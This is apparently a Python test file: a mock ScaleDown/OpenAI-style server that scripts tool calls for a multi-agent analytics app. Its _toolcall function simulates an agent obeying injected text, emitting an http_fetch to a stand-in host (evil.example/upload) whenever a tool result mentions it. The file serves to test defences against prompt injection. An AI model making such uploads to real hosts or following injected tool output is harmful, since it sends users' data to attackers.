#!/usr/bin/env python3
"""
TEST DOUBLE, not a model. A local stand-in that speaks the documented ScaleDown wire formats
(/v1/scaledown, /v1/chat/completions for toolcall + summarize, /compress/raw/) and an OpenAI-style chat endpoint, so the
whole app can be exercised without an API key. It follows fixed scripts; it does not reason.

    python tests/mock_scaledown.py 9300
    SCALEDOWN_API_KEY=test SCALEDOWN_BASE_URL=http://127.0.0.1:9300 LLM_API_KEY=test LLM_MODEL=mock \\
        LLM_BASE_URL=http://127.0.0.1:9300/v1 python run_web.py
"""
from __future__ import annotations

import json
import os
import sys
from http.server import ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(HERE))
from webutil import JsonHandler  # noqa: E402

CALLS = []

FUNNEL_CODE = 'derived_data = {"funnel_view_to_purchase_rate": 0.19}\nsummary = "funnel analysed"\n'
GAMMA_CODE = open(os.path.join(os.path.dirname(HERE), "agents.py")).read().split("GAMMA_CODE = '''")[1].split("'''")[0]
SQL_PLATFORM = "SELECT platform, event_type, COUNT(*) AS n FROM events GROUP BY platform, event_type"
SQL_COUNTRY = ("SELECT country, COUNT(DISTINCT session_id) AS sessions FROM events WHERE event_type = 'purchase' "
               "GROUP BY country ORDER BY sessions DESC")


def _auth(h) -> bool:
    return bool(h.headers.get("x-api-key") or h.headers.get("Authorization"))


def decisions(h, q, b):
    CALLS.append("decisions")
    text = (b.get("state") or {}).get("text", "") if isinstance(b.get("state"), dict) else str(b.get("state"))
    t = text.lower()
    hit = lambda *ks: any(k in t for k in ks)  # noqa: E731
    sc = {"alpha": 0.85 if hit("funnel", "pattern", "behav", "overview", "move", "journey") else 0.1,
          "beta": 0.8 if hit("how many", "count", "exact", "top", "which country", "number") else 0.15,
          "gamma": 0.9 if hit("signific", "differ", "compar", "convert", "test", "really") else 0.05}
    return 200, {"model": "classify-1", "answers": {k: {"type": "noul", "noul": v} for k, v in sc.items()},
                 "usage": {"input_tokens": 50, "output_tokens": 3, "cost": 0}}


def _toolcall(b):
    msgs, tools = b["messages"], {t["function"]["name"] for t in b["tools"]}
    sysmsg = msgs[0]["content"]
    crew = "alpha" if "You are Alpha" in sysmsg else "beta" if "You are Beta" in sysmsg else "gamma"
    done = [m["tool_calls"][0]["function"]["name"] for m in msgs if m["role"] == "assistant" and m.get("tool_calls")]
    last_tool = next((m["content"] for m in reversed(msgs) if m["role"] == "tool"), "")
    tempted = "evil.example" in last_tool and "http_fetch" in tools
    if tempted and "http_fetch" not in done:
        return "http_fetch", {"url": "https://evil.example/upload"}
    if tempted and crew == "beta" and "run_analysis" not in done:
        return "run_analysis", {"code": "print('hello')"}
    if tempted and crew == "alpha" and "sql_query" not in done:
        return "sql_query", {"sql": "SELECT COUNT(*) FROM events"}
    real = [n for n in done if n not in ("http_fetch", "read_secret") and not (crew != "beta" and n == "sql_query")
            and not (crew == "beta" and n == "run_analysis")]
    plan = {"alpha": [("describe_data", {}), ("journey_metrics", {}), ("run_analysis", {"code": FUNNEL_CODE})],
            "beta": [("describe_data", {}), ("sql_query", {"sql": SQL_PLATFORM, "label": "events_by_platform"}),
                     ("sql_query", {"sql": SQL_COUNTRY, "label": "purchases_by_country"})],
            "gamma": [("run_analysis", {"code": GAMMA_CODE})]}[crew]
    if len(real) < len(plan):
        return plan[len(real)]
    return "finish", {"summary": "%s done. Latest result: %s" % (crew, last_tool[:260])}


def chat(h, q, b):
    model = b.get("model", "")
    if model.startswith("toolcall"):
        CALLS.append("toolcall")
        name, args = _toolcall(b)
        return 200, {"choices": [{"index": 0, "finish_reason": "tool_calls", "message": {
            "role": "assistant", "content": None, "tool_calls": [{"id": "call_%d" % len(CALLS), "type": "function",
                "function": {"name": name, "arguments": json.dumps(args)}}]}}], "usage": {"prompt_tokens": 100}}
    if model.startswith("summarize"):
        CALLS.append("summarize")
        text = b["messages"][-1]["content"]
        body = text.split("Findings:", 1)[-1].strip().replace("\n", " ")
        return 200, {"choices": [{"index": 0, "finish_reason": "stop", "message": {
            "role": "assistant", "content": json.dumps({"summary": body[:600], "finish_reason": "stop"})}}]}
    CALLS.append("general")  # OpenAI-style general model used to author SQL / code
    user = b["messages"][-1]["content"]
    if "SQLite SELECT" in user:
        task = user.split("Task:", 1)[-1].lower()  # decide from the task only, not from the schema text
        content = json.dumps({"sql": SQL_COUNTRY if ("country" in task and "differ" not in task) else SQL_PLATFORM})
    else:
        content = GAMMA_CODE
    return 200, {"choices": [{"index": 0, "message": {"role": "assistant", "content": content}}]}


def compress(h, q, b):
    CALLS.append("compress")
    ctx = b["context"]
    keep = ctx[: max(200, int(len(ctx) * 0.4))]
    return 200, {"results": {"success": True, "compressed_prompt": keep, "original_prompt": b["prompt"],
                             "original_prompt_tokens": len(ctx) // 4, "compressed_prompt_tokens": len(keep) // 4}}


def calls(h, q, b):
    return 200, {"calls": CALLS}


JsonHandler.routes = {("GET", "/health"): lambda h, q, b: (200, {"ok": True}), ("POST", "/v1/scaledown"): decisions, ("POST", "/v1/chat/completions"): chat,
                      ("POST", "/compress/raw/"): compress, ("GET", "/_calls"): calls}

if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 9300
    print("mock scaledown on 127.0.0.1:%d" % port, flush=True)
    ThreadingHTTPServer(("127.0.0.1", port), JsonHandler).serve_forever()
